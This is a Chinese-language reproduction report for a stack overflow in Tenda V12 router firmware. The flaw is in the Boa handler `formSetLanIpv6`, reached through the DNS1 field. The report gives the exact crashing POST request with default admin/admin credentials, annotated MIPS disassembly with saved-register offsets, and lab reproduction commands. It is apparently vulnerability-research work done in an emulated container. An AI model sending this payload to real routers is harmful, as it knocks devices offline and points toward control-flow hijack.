# VULN-v12-bof2-formsetlanipv6 —— Tenda V12 V56.1.1.11 `/boaform/formSetLanIpv6` `DNS1` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；
  MIPS32 大端 / uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（内存破坏线），由静态污点分析定位，本报告为独立复现。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formSetLanIpv6`
  （boa `0x430668`，URL `/boaform/formSetLanIpv6`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formSetLanIpv6` 发
  `application/x-www-form-urlencoded` POST，字段
  `dhcpMode=1`、`dhcpRangeStart=fd00::2`、`dhcpRangeEnd=fd00::ff`、`DNSSwitch=1`、`DNS2=`（空）、
  `DNS1=<≥52 字节的串>`
- 可观察现象（对照 → 触发）：
  - 对照 1：`DNS1=fd00::1`（7 字节，合法 IPv6）→ `HTTP/1.0 200 OK`，body `{"errCode":0}`，
    随后 `GET /admin/login.asp` → 200，Boa 存活
  - 对照 2：`DNS1=51×A`（比 saved `$fp` 差 1 字节）→ `HTTP/1.0 200 OK`，`{"errCode":0}`，Boa 存活
  - 触发：`DNS1=52×A` → **请求没有任何响应字节，TCP 连接被对端关闭**；随后 3 次
    `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
- 证据（本目录）：
  - `evidence/VULN-v12-bof2-formsetlanipv6.pcap` —— 103 帧真实抓包（31,380 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-bof2-formsetlanipv6.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）；管理员会话（`boa.conf` 配了
  `Auth /boaform/admin /var/boaUser.passwd`，未登录的 POST 被 Boa 302 到 `/admin/login.asp`，
  handler 不执行）。登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）
  → `301 easySet.html`；Boa 按**源 IP** 记授权，不设 cookie。默认凭据 `admin`/`admin` 来自
  `/etc/config_default.xml` 的 `SUSER_NAME`/`SUSER_PASSWORD`（entry 把这两项写进 MIB）。
- **进入 DNS1 分支的请求字段（scaffold，全部是请求参数，未改容器/未预置 MIB）**：
  - `dhcpMode=1`：handler 用 `boaGetVar("dhcpMode")` 取首字符，`'1'` → `0x18($fp)=2`
    （0x4311b8..0x4311bc），`'0'` → 3，空 → 0。只有 `0x18($fp)==2` 才在 0x4312b4
    （`bne $v0,2 → 0x431a60`）**不**跳过 DHCPv6/DNS 块。
  - `dhcpRangeStart` / `dhcpRangeEnd`：`inet_pton(AF_INET6=10, ...)` 必须成功（0x4312f8 / 0x431398），
    否则提前以 errCode 1 + "Invalid DHCP start IP-address value!" 返回。本报告用 `fd00::2` / `fd00::ff`。
  - `DNSSwitch=1`：0x4317dc..0x4317e0 检查首字符 `'1'`（0x31）才进入 DNS1/DNS2 分支；
    其它值跳 0x431a60 跳过整块。
  - `DNS2=`（空）：`DNS2` 也 `strcpy` 到**同一个** `fp+0x144`（0x431980）；若非空，短的 DNS2 会把
    DNS1 的溢出内容覆盖掉，所以必须为空才能让 DNS1 的溢出留到函数尾声。
- 这些字段是**请求参数**，不是 MIB 预置：容器是 fresh 的（entry 只写了 SUSER_NAME/SUSER_PASSWORD），
  没有用 `/bin/mib set` 预置任何键。上一轮把「MIB 环境提前返回」当作阻塞，实际原因是
  `dhcpMode` 缺省/为 0 → 0x18($fp)!=2 → 0x431a60（走成功 JSON `{"errCode":0}`，看不出走了跳过路径）。
- 证据强度边界（如实）：
  - 证明的是**内存破坏 → 进程崩溃（DoS）**：`DNS1=52` 时 `strcpy` 的 NUL 落在 saved `$fp`
    （`fp+0x178`），函数 `lw $fp, 0x178($sp)` 恢复出被破坏的帧指针，返回后进程崩溃。
  - **未**构造可控 `$ra`（saved `$ra` 在 `fp+0x17c`，距目的缓冲区 0x38=56 字节；要写到它需要
    `DNS1` ≥56 字节）；本轮只做到「写坏 saved `$fp` 即崩溃」，没有 ROP/可控跳转验证，
    不声称 RCE 或控制流劫持。
  - 崩溃后容器**不会**自动拉起 Boa（entry.sh supervisor 的 grep 自匹配 bug，见 §3 差异 3），
    复跑需 `docker restart`。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像 tag 按脱敏约定不在交付件中出现；`docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒（`HEALTHCHECK` 打
  `/admin/login.asp`，要求 200 且含 `formLogin`）。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改；详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项；本漏洞路径所需的 `mib_set(0x13b)`（DNSSwitch）与
     `mib_chain_clear/add(0x193, ...)` 在本镜像里正常返回：请求有 200 `{"errCode":0}` 且进程存活，
     崩溃由 `DNS1` 长度决定。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：entry.sh 的判活是
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'`，`ps` 输出必然包含 `grep`
     自身命令行（含该字符串），`grep -q` 恒为 0，所以判活永远认为 Boa 还在。触发崩溃后的容器里
     Boa 一直死着，**复跑（包括 `repro-verify.sh` 再跑一遍 PoC）前必须 `docker restart`**。
     容器显示 healthy 只是 healthcheck 还没转 unhealthy。这是实验镜像的运维差异，不是目标固件行为。
  4. `docker restart` 之后 `-P` 的宿主端口**可能变化**，重启后必须重新
     `docker port <name> 80/tcp` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现 + 起新容器（每次触发崩溃后重来都从这步起）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200（约 1–2 秒）

# 1) 单独跑 PoC（自带基线 + 对照 + 触发；末态容器内 Boa 已死）
REPRO_NONCE=RV-local-0000000000000003 \
  python3 poc/vuln-v12-bof2-formsetlanipv6.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 无 /proc，用手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-bof2-formsetlanipv6 \
     --port "$PORT" --iface lo0 --max-secs 14
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-bof2-formsetlanipv6.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-bof2-formsetlanipv6 --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-bof2-formsetlanipv6 evidence/VULN-v12-bof2-formsetlanipv6.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-bof2-formsetlanipv6

# 3) 重启容器（上一轮 PoC 已经把 Boa 打崩）、取新端口，再用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-bof2-formsetlanipv6.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-bof2-formsetlanipv6 --nonce "$NONCE" --update-manifest
```

（Linux 上可用 `repro-verify.sh ... --capture-port "$PORT" --update-manifest` 一体化抓包；
本机是 macOS，抓包状态靠 dumpcap 自己的 `-a duration:14` flush，`stop` 会等到进程退出。）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-bof2-formsetlanipv6.pcap`，103 帧，31,380 字节，sha256
  `0d64c7ecdb7c044a847d6eb2a061490658e17fceaff3bacda8932b228d55cec7`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56892`，
  2026-12-19T05:06:14Z → 2026-12-19T05:06:19Z，tag `VULN-v12-bof2-formsetlanipv6`
- 本次运行 nonce：`RV-e8ea8725287f13f09473d104`（`MANIFEST.json` 的 `nonce` 字段）。每个
  HTTP 请求都带 `X-Repro-Nonce` 头；PCAP 原始字节里在 10 帧出现（帧 5,17,29,41,53,65,77,87,94,101）：
  `tshark -r evidence/VULN-v12-bof2-formsetlanipv6.pcap -Y 'tcp contains "RV-e8ea8725287f13f09473d104"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code -e http.content_length`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin`（CL 97） | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formSetLanIpv6`（CL 98，`DNS1=fd00::1`） | 33 | `200`（`{"errCode":0}`） | 对照 1：7 字节，正常返回 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照 1：Boa 存活 |
| 53 | `POST /boaform/formSetLanIpv6`（CL 138，`DNS1` 51 字节） | 57 | `200` | 对照 2：差 1 字节到 saved `$fp` |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 2：Boa 存活 |
| 77 | `POST /boaform/formSetLanIpv6`（CL 139，`DNS1` 52 字节） | — | **无响应** | 触发：NUL 落在 saved `$fp`@`fp+0x178` |
| 87 / 94 / 101 | `GET /admin/login.asp` ×3 | — | **无响应** | 触发后 Boa 已死（3 次连接失败） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formSetLanIpv6` @ `0x430668`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x430674  addiu $sp, $sp, -0x180        ; frame = 0x180
0x430678  sw    $ra, 0x17c($sp)         ; saved $ra
0x43067c  sw    $fp, 0x178($sp)         ; saved $fp
0x430680  sw    $s0, 0x174($sp)         ; saved $s0
0x430684  move  $fp, $sp
...
; 门 1: dhcpMode 首字符 '1' -> 0x18($fp)=2
0x4310e8  jalr  boaGetVar(req, "dhcpMode", "")
0x4311b8  addiu $t8, $zero, 2
0x4311bc  sw    $t8, 0x18($fp)          ; '1' -> 2 ; '0' -> 3 (0x431194/0x431198)
0x4312b4  bne   $v0, 2, 0x431a60        ; != 2 跳过整个 DHCPv6/DNS 块
; 门 2: IPv6 地址校验（inet_pton AF_INET6=10）通过才继续
0x4312f8  jalr  inet_pton(10, dhcpRangeStart, fp+0xd4)
0x431398  jalr  inet_pton(10, dhcpRangeEnd,   fp+0xe4)
; 门 3: DNSSwitch 首字符 '1' 才进 DNS 分支
0x43173c  jalr  boaGetVar(req, "DNSSwitch", "")
0x4317dc  addiu $t8, $zero, 0x31        ; '1'
0x4317e0  bne   $v0, $t8, 0x431a60
0x4317f4  jalr  mib_chain_clear(0x193)
0x43181c  jalr  boaGetVar(req, "DNS1", "")
0x431830  lb    $t8, ($t8)              ; DNS1[0]
0x431834  beqz  $t8, 0x431930           ; 空 -> 跳过
0x43183c  addiu $t8, $fp, 0x144         ; dest = fp+0x144
0x431844  lw    $a1, 0x20($fp)          ; src  = DNS1 的值
0x431848  lw    $t8, -0x6efc($gp)       ; GOT[strcpy] = 0x4cf420
0x431850  jalr  $t9                     ; strcpy(fp+0x144, DNS1)  ← 无长度检查
...
0x43196c  addiu $t8, $fp, 0x144         ; DNS2 也拷到同一 buffer
0x431980  jalr  $t9                     ; strcpy(fp+0x144, DNS2)  ← 同 sink
...
0x431d1c  lw    $ra, 0x17c($sp)
0x431d20  lw    $fp, 0x178($sp)
0x431d24  lw    $s0, 0x174($sp)
0x431d28  addiu $sp, $sp, 0x180
0x431d2c  jr    $ra
```

- 目的缓冲区：`$fp+0x144`；帧 `0x180`，saved `$s0` 在 `$fp+0x174`（距目的 0x30=48），
  saved `$fp` 在 `$fp+0x178`（距目的 0x34=52 字节），saved `$ra` 在 `$fp+0x17c`（距目的 0x38=56 字节）。
- 阈值实测与偏移完全吻合：`DNS1` 长度 L 写入 `0x144..0x144+L`（末尾 NUL 在 `0x144+L`）。
  L=51 → NUL 在 `0x177`，不碰 saved `$fp` → 存活；
  L=52 → NUL 在 `0x178`（saved `$fp` 字节）→ 返回时 `lw $fp` 得到被破坏的帧指针 → 崩。
- 同一函数里 `DNS2` 的 `strcpy`（0x431980）是同一个 sink/同一目标，属于同一漏洞面；本报告不单列，
  PoC 固定发空 `DNS2=`，以免它覆盖 DNS1 的溢出。
- 其余 `strcpy`（如 0x4307d8 等，目标是 `fp+0x4c`，源为 `multilang()` 的固定文案）不是攻击者可控的
  `boaGetVar` 数据，未列为漏洞。

### 5.3 关键响应 / 观测

- 触发帧 77 的 HTTP 请求头包含 `X-Repro-Nonce: RV-e8ea8725287f13f09473d104`，
  请求体 `dhcpMode=1&dhcpRangeStart=fd00::2&dhcpRangeEnd=fd00::ff&DNSSwitch=1&DNS2=&DNS1=` + 52 个 `A`。
- 触发后 TCP 连接被对端关闭且**没有任何响应字节**（PoC 输出 `status=None raw=0`），
  随后 3 次 `GET /admin/login.asp` 全部连接失败（容器内 `ps` 可见 `qemu-mips-static /bin/boa`
  进程消失 —— 这是运维观测，不属于 PoC 证据）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 1 | `DNS1=fd00::1`（7 字节，合法 IPv6）+ scaffold 字段 | 200，`errCode 0`，存活 | 200 `{"errCode":0}`，`GET /admin/login.asp` 200（帧 29-45） |
| 对照 2 | `DNS1=`51 字节 + scaffold 字段 | 200，存活 | 200 `{"errCode":0}`，200（帧 53-69） |
| 触发 | `DNS1=`52 字节 + scaffold 字段 | 崩溃 | 无响应、连接关闭；3 次存活探测全失败（帧 77-101） |

判定：`poc/vuln-v12-bof2-formsetlanipv6.py` 的 6 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP / 可控跳转，因此
  **不声称 RCE**。saved `$ra` 距缓冲区 56 字节（长度 ≥56 时会把 `$ra` 写成攻击者字节），
  但那只是崩溃地址可控，能否变成代码执行未验证。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- 同 handler 的其余参数（`dhcpRangeStart` 等）在 `inet_pton` 前就按 IPv6 校验，不可直接用来溢出。
- 未完成/未尝试的同轮静态候选（本轮时间只交付本项）：
  - `formIPsec`（remoteip/esp_ekey/esp_akey/ah_key 等 `strcpy`，saveConf=1 路径需 `mib_chain` 0x410
    相关 MIB 链初始化，本镜像缺该链，未打通）；
  - `formSetVPN`（server/userName/password，`mib_get(0xdc,...)` 返回 0 导致 "Configuration error"）；
  - `formWlSiteSurvey`（key0/pskValue，依赖 wlan 扫描数据，本容器无无线数据）。
  这些未做成可复现实验，不声称。
- 崩溃后 Boa 不会自动拉起（entry.sh supervisor grep 自匹配 bug，§3 差异 3），复跑需人工
  `docker restart`；`repro-verify.sh` 复核用的是重启后的新容器与新端口。
- 没有发现提示注入或可疑指令型内容（固件字符串与响应体均当作数据）。

## 8. 参考

- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`
- 反汇编：`work/rootfs/bin/boa`（Boa/0.93.15，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`），`formSetLanIpv6` @ `0x430668`
- 同轮已交付的同类漏洞：`REPORT-VULN-v12-bof-forml2tp.md`、`REPORT-VULN-v12-bof-formwlansetup.md`
